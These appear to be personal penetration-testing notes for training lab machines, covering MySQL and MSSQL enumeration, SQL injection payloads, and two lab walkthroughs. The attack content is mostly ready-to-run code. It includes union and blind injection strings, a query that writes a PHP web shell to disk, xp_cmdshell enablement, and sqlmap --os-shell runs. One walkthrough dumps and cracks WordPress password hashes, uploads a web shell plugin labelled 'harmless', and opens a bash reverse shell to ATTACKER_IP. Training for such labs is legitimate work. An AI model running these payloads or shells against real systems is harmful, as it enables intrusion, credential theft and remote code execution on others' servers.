
```
SELECT user, authentication_string FROM mysql.user WHERE user = 'offsec';
impacket-mssqlclient Administrator:Lab123@192.168.50.18 -windows-auth
SELECT @@version;
SELECT name FROM sys.databases;
SELECT * FROM offsec.information_schema.tables;
USE master;
GO
SELECT * FROM sysusers;
GO




└─# mysql -u root -p'root' -h 192.168.124.16 -P 3306 --skip-ssl
SELECT user, host, plugin FROM mysql.user WHERE user='offsec';

```


## 🧠 Pentest Command Reference – SQL Enumeration (MySQL & MSSQL)

### 🐬 **MySQL Enumeration (VM 1 & 3)**

#### 🔗 Connect to MySQL (Skip SSL error)

```bash
mysql -u root -p'root' -h <target_ip> -P 3306 --skip-ssl
```

#### 📦 Show available databases

```sql
SHOW DATABASES;
```

#### 🎯 Use a specific database

```sql
USE <database_name>;
```

#### 📑 Show tables in current DB

```sql
SHOW TABLES;
```

#### 🔍 Describe table structure

```sql
DESCRIBE <table_name>;
```

#### 🔎 View all users in users table

```sql
SELECT * FROM users;
```

#### 🔍 Find MySQL users & plugin info

```sql
SELECT user, host, plugin FROM mysql.user;
```

---

### 🧠 **MSSQL Enumeration (VM 2)**

#### 🔗 Connect using `sqsh` or `impacket:mssqlclient.



```bash
mssqlclient.py -windows-auth 'DOMAIN/user:pass'@<target_ip>
```

#### 🧰 Check available databases

```sql
SELECT name FROM sys.databases;
```

#### 🔄 Switch to master DB

```sql
USE master;
GO
```

#### 📋 List users from `sysusers` table

```sql
SELECT * FROM sysusers;
GO
```

#### 🔍 Get database logins

```sql
SELECT name FROM syslogins;
GO
```

---

```
' or 1=1 in (select @@version) -- //
```
```
' or 1=1 in (SELECT password FROM users WHERE username = 'admin') -- //
```

```
' ORDER BY 1-- //
```

```
%' UNION SELECT 'a1', 'a2', 'a3', 'a4', 'a5' -- //
```

```
' UNION SELECT null, null, database(), user(), @@version  -- //
```

```
' union select null, table_name, column_name, table_schema, null from information_schema.columns where table_schema=database() -- //
```

>blind sqli. 

```
http://192.168.50.16/blindsqli.php?user=offsec' AND 1=1 -- //
```



```
impacket-mssqlclient Administrator:Lab123@192.168.50.18 -windows-auth
EXECUTE sp_configure 'show advanced options', 1;
RECONFIGURE;
EXECUTE sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
EXECUTE xp_cmdshell 'whoami';

```

UNION-based SQLi

```
' UNION SELECT "<?php system($_GET['cmd']);?>", null, null, null, null INTO OUTFILE "/var/www/html/tmp/webshell.php" -- //
```
>SQL MAP

sqlmap -u http://192.168.50.19/blindsqli.php?user=1 -p user
sqlmap -u http://192.168.50.19/blindsqli.php?user=1 -p user --dump

First, we need to intercept the POST request via Burp and save it as a local text file on our Kali VM.

```
POST /search.php HTTP/1.1
Host: 192.168.50.19
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:91.0) Gecko/20100101 Firefox/91.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Content-Type: application/x-www-form-urlencoded
Content-Length: 9
Origin: http://192.168.50.19
Connection: close
Referer: http://192.168.50.19/search.php
Cookie: PHPSESSID=vchu1sfs34oosl52l7pb1kag7d
Upgrade-Insecure-Requests: 1

item=test

sqlmap -r post.txt -p item  --os-shell  --web-root "/var/www/html/tmp"
```


DIRSEARCH -U HTTP://

 
# Labs - VM1

### 📌 Objective

Exploit a **manual SQL Injection** in a vulnerable WordPress plugin to extract credentials, gain WP admin access, upload a shell, and retrieve the flag.

---

### 🔍 Step-by-Step

#### 🧱 1. Setup

```bash
echo "192.168.XX.XX alvida-eatery.org" >> /etc/hosts
```

- Browse: `http://alvida-eatery.org`
    

---

#### 🔎 2. CMS Identification

- Use `Wappalyzer` or `WhatWeb`: WordPress detected
    

---

#### 🚨 3. Plugin Enumeration

```bash
wpscan --url http://alvida-eatery.org --enumerate ap,u,t
```

- Found vulnerable plugin: **Perfect Survey < v1.5.2**
    
- Known unauthenticated SQLi in:
    

```
/wp-admin/admin-ajax.php?action=get_question&question_id=1
```

---

#### 💉 4. SQL Injection – Manual

Test for SQLi:

```http
http://alvida-eatery.org/wp-admin/admin-ajax.php?action=get_question&question_id=1'
```

Dump credentials:

```http
http://alvida-eatery.org/wp-admin/admin-ajax.php?action=get_question&question_id=1 UNION SELECT 1,1,user_login,user_pass,0,0,null,null,null,null,null,null,null,null,null FROM wp_users
```

---

#### 🔓 5. Password Cracking

```bash
echo '$P$BINTaLa8QLMqeXbQtzT2Qfizm2P/nI0' > hash.txt
hashcat -m 400 -a 0 hash.txt /usr/share/wordlists/rockyou.txt
# Password: hullabaloo
```

---

#### 🔐 6. WordPress Admin Login

- URL: `http://alvida-eatery.org/wp-login.php`
    
- Login: `admin:hullabaloo`
    

---

#### ☠️ 7. Remote Code Execution (Web Shell)

##### 🛠️ Shell Plugin Structure

`shell_plugin/shell_plugin.php`:

```php
<?php
/*
Plugin Name: Shell Plugin
*/
if (isset($_GET['cmd'])) {
  echo "<pre>";
  system($_GET['cmd']);
  echo "</pre>";
}
?>
```

##### 📦 Create & Upload Plugin

```bash
zip -r shell_plugin.zip shell_plugin/
# Upload via WP Admin > Plugins > Upload Plugin
```

##### 🔍 Access Shell:

```bash
http://alvida-eatery.org/wp-content/plugins/shell_plugin/shell_plugin.php?cmd=whoami
```

---

#### 🌀 8. Reverse Shell

On attacker machine:

```bash
nc -lvnp 4444
```

On web shell:

```bash
http://alvida-eatery.org/wp-content/plugins/shell_plugin/shell_plugin.php?cmd=bash+-c+'bash+-i+>&+/dev/tcp/ATTACKER_IP/4444+0>&1'
```

---

#### 🏁 9. Get the Flag

```bash
cd /var/www/
cat flag.txt
# OS{<your_flag_here>}
```

---

### ✅ Takeaways

- Manual SQLi requires precision (watch for extra spaces!)
    
- WordPress plugin upload needs proper structure
    
- WPScan + PoC from wpscan.com saved hours
    
- Hash format $P$ → Hashcat mode 400
    

---

Let me know if you want a second version with **reverse shell via plugin payload directly** or Obsidian callouts style!




# Labs -VM 2

vulnerable form 

└─# sqlmap -u http://192.168.179.48/index.php --forms                                
└─# sqlmap -u http://192.168.179.48/index.php --forms --dbs                          
└─# sqlmap -u http://192.168.179.48/index.php --forms -D animal_planet --tables -dump      
└─# sqlmap -u http://192.168.179.48/index.php --forms --os-shell          
##  Manual SQL Injection

- Target param: `mail-list`
    
- Critical mistake: **extra space before `UNION` caused syntax errors**.
    
- Corrected payload:
    

```http
mail-list='UNION SELECT NULL,NULL,NULL,NULL,@@version,NULL-- -
```

✅ Response:

```html
<span>8.0.29</span>
```

---

### 🗃 Step 5: Read System Files

```http
mail-list='UNION SELECT NULL,NULL,NULL,NULL,LOAD_FILE('/etc/passwd'),NULL-- -
```

✅ Output:

```
root:x:0:0:root:/root:/bin/bash
mysql:x:106:113:...
```

---

### 🎯 Step 6: Retrieve the Flag

```http
mail-list='UNION SELECT NULL,NULL,NULL,NULL,LOAD_FILE('/var/www/flag.txt'),NULL-- -
```

✅ Output:

```
OS{24c8c55692a89e760bddca252a8ea628}
```

---

### ✅ Lessons Learned

- Manual SQLi requires precision — **extra whitespace can break payloads**.
    
- Use Burp’s **Raw** or **Hex** view to check for invisible characters.
    
- Always retype sensitive payloads.
    
- SQLi → `LOAD_FILE()` → Flag 🏁
    

---

php shell - 
```
<?php
/*
Plugin Name: Shell Plugin
Description: A harmless plugin 😉
Version: 1.0
Author: You
*/

if (isset($_GET['cmd'])) {
    echo "<pre>";
    system($_GET['cmd']);
    echo "</pre>";
}
?>

```